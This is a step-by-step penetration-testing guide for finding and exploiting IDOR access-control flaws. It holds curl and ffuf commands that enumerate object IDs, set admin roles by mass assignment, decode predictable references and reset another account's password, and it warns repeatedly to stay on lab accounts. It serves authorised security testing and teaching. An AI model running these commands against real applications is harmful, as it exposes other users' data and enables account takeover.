> **Purpose:** IDOR is a missing ownership check, nothing more. The application authenticates you, then fetches the object you named without asking whether it belongs to you. The work is finding every place an object is named — path segments, query parameters, JSON bodies, hidden fields, cookies — and testing each one against a second account. A single unchecked reference can hand over another user's data or an admin action.

## Detect IDOR

### Step 01 — Map the object references

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -b "session=<COOKIE_VALUE>" "http://<TARGET_IP>/<PATH>" | grep -Ei "input|hidden|data-|/api/"
curl -sS "http://<TARGET_IP>/static/js/app.js" | grep -Eo "(/api/[^\"']+|id=[0-9]+|uid=[0-9]+|file=[^\"']+)"
curl -sS -b "session=<COOKIE_VALUE>" "http://<TARGET_IP>/api/v1/users/1" | head
```

**Look for:** numeric IDs, UUIDs, filenames, e-mail addresses, and role fields in URLs, JSON, hidden inputs, and JavaScript.
**Decision:** any reference that names another object → Step 02. References are opaque tokens → Step 04.
**Next:** Step 02.
**Common mistake:** testing only the visible URL. The same object is often referenced in an AJAX endpoint that the page calls after load.
**Evidence:** the endpoint, the parameter, and the object type it names.

### Step 02 — Test horizontal access with a second account

**Priority:** Core · **Run on:** Kali · **Status:** Documented

**Prerequisites:** two lab accounts you control. Never test another user's data outside an authorised scope.

```bash
curl -sS -b "session=<COOKIE_VALUE>" "http://<TARGET_IP>/documents.php?id=102"
curl -sS -b "session=<COOKIE_VALUE>" "http://<TARGET_IP>/api/v1/users/102"
curl -sS -b "session=<COOKIE_VALUE>" -o /dev/null -w "%{http_code} %{size_download}\n" "http://<TARGET_IP>/download.php?file_id=102"
```

**Look for:** the second account's data returned while your session belongs to the first account.
**Decision:** another user's object is returned → confirmed IDOR; capture both accounts as proof. The server returns `403` or an empty object → the check exists on this endpoint; try another reference.
**Next:** Step 03.
**Common mistake:** comparing two responses from the same account. The point is cross-account: user A's cookie, user B's object.
**Evidence:** the two accounts, the request, and the other user's data (redacted).

### Step 03 — Test vertical and role parameters

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -b "session=<COOKIE_VALUE>" -X POST -d "role=admin&user_id=45" "http://<TARGET_IP>/update_profile.php"
curl -sS -b "session=<COOKIE_VALUE>" -X PUT -H "Content-Type: application/json" -d '{"role":"admin","is_admin":true}' "http://<TARGET_IP>/api/v1/users/1"
curl -sS -b "session=<COOKIE_VALUE>" "http://<TARGET_IP>/admin/users" -o /dev/null -w "%{http_code}\n"
```

**Look for:** a role change that persists, or an admin page that now returns `200`.
**Decision:** the role changes → privilege escalation; go to Step 06. The field is ignored → mass assignment is blocked; keep testing object references.
**Next:** Step 06.
**Common mistake:** assuming a hidden field is validated because it is not in the form. If the API accepts it in the body, the server decides.
**Evidence:** the request, the before/after role, and access to the admin function.

### Step 04 — Decode structured references

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
echo "ZmlsZV8xMjMucGRm" | base64 -d
echo -n "file_124.pdf" | base64
echo -n "file_1.pdf" | md5sum
for i in {1..10}; do h=$(echo -n "file_$i.pdf" | md5sum | awk '{print $1}'); printf "%s " "$i"; curl -sS -o /dev/null -w "%{http_code} %{size_download}\n" "http://<TARGET_IP>/download.php?filename=$h"; done
```

**Look for:** base64 that decodes to a filename or ID, an MD5 pattern derived from a predictable name, or a UUID whose version indicates a timestamp.
**Decision:** a predictable scheme emerges → Step 05. The reference is a random server-side value → enumeration is not practical; look for a leak elsewhere.
**Next:** Step 05.
**Common mistake:** treating base64 as encryption. It is encoding; decode it, change the value, and re-encode it.
**Evidence:** the decoded value, the scheme, and the object it opens.

### Step 05 — Enumerate at scale

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
ffuf -w <(seq 1 500) -u "http://<TARGET_IP>/api/v1/users/FUZZ" -H "Cookie: session=<COOKIE_VALUE>" -mc 200 -fs 42
ffuf -w <(seq 1 500) -u "http://<TARGET_IP>/download.php?file_id=FUZZ" -H "Cookie: session=<COOKIE_VALUE>" -mc 200 -fs 404
for id in $(seq 1 20); do curl -sS -b "session=<COOKIE_VALUE>" "http://<TARGET_IP>/documents.php?id=$id" | grep -Ei "owner|filename|invoice|total"; done
```

**Look for:** a stable response size for "not found" and a different size or body for real objects.
**Decision:** many objects return → sample a few, prove they belong to other users, and stop before dumping the database. Only your own objects return → the check is per-object; try a different endpoint.
**Next:** Step 06.
**Common mistake:** using `-mc all` and drowning in 403s. Filter by status and baseline size (`-fs`), and throttle to avoid locking accounts.
**Evidence:** the wordlist, the filter used, and a handful of cross-account objects.

## Exploit

### Step 06 — Chain the reference into impact

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** a confirmed reference to another user's object or an admin-only action. This reads or changes another account's data; use lab accounts only.

```bash
curl -sS -b "session=<COOKIE_VALUE>" -X POST -H "Content-Type: application/json" -d '{"uid":1,"password":"<NEW_PASSWORD>","is_admin":true}' "http://<TARGET_IP>/change_password.php"
curl -sS -b "session=<COOKIE_VALUE>" "http://<TARGET_IP>/admin/users"
curl -sS -u "<USERNAME>:<PASSWORD>" "http://<TARGET_IP>/api/v1/users/1"
```

**Look for:** a password change on another account, an admin page, or exported data that leads to a login.
**Decision:** takeover confirmed → capture proof and log out of any account you modified. Only read access → report the data exposure with scope and count.
**Next:** credential reuse or the relevant service page.
**Common mistake:** changing an admin password on a shared lab and locking everyone out. Use a throwaway account, or stop at read access.
**Evidence:** the reference, the action, the before/after state, and the cleanup.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| Numeric object IDs | Cross-account test (Step 02) | Test only your own account |
| Base64 reference | Decode, edit, re-encode (Step 04) | Treat it as encrypted |
| `403` on one endpoint | Try another reference (Step 01) | Declare the app secure |
| Role field accepted | Check for escalation (Step 03) | Assume it is ignored |
| Predictable hash | Enumerate a sample (Step 05) | Dump every object |
| Read access to PII | Report scope and stop | Exfiltrate the whole table |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `403` for every object | Ownership check works | Try a different endpoint or verb |
| Same page for every ID | App renders a generic error | Compare status and size, not HTML |
| `401` after replay | Session is bound to IP or expired | Refresh the cookie from the browser |
| Enumeration returns nothing | IDs are random UUIDs | Look for a leak in JS or an API response |
| Role change ignored | Server-side allowlist | Test object references instead |
| Account locked | Too many requests | Slow down and use a single account |

## Evidence

- The endpoint, parameter, and object type.
- The two accounts used and the cross-account response.
- The decoded reference scheme, if encoded.
- The impact: data exposed, role changed, or account taken over.
- Cleanup of any change you made.

## References

- `man curl`, `man ffuf`.
- OWASP IDOR: <https://owasp.org/www-project-top-ten/2017/A5_2017-Broken_Access_Control>
- PortSwigger access control: <https://portswigger.net/web-security/access-control>

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the locally installed `curl` and `ffuf`. No target was contacted, so every step is **Documented**. Reference schemes and authorization behaviour are application specific; Step 06 is **Advanced** and changes another account's state.
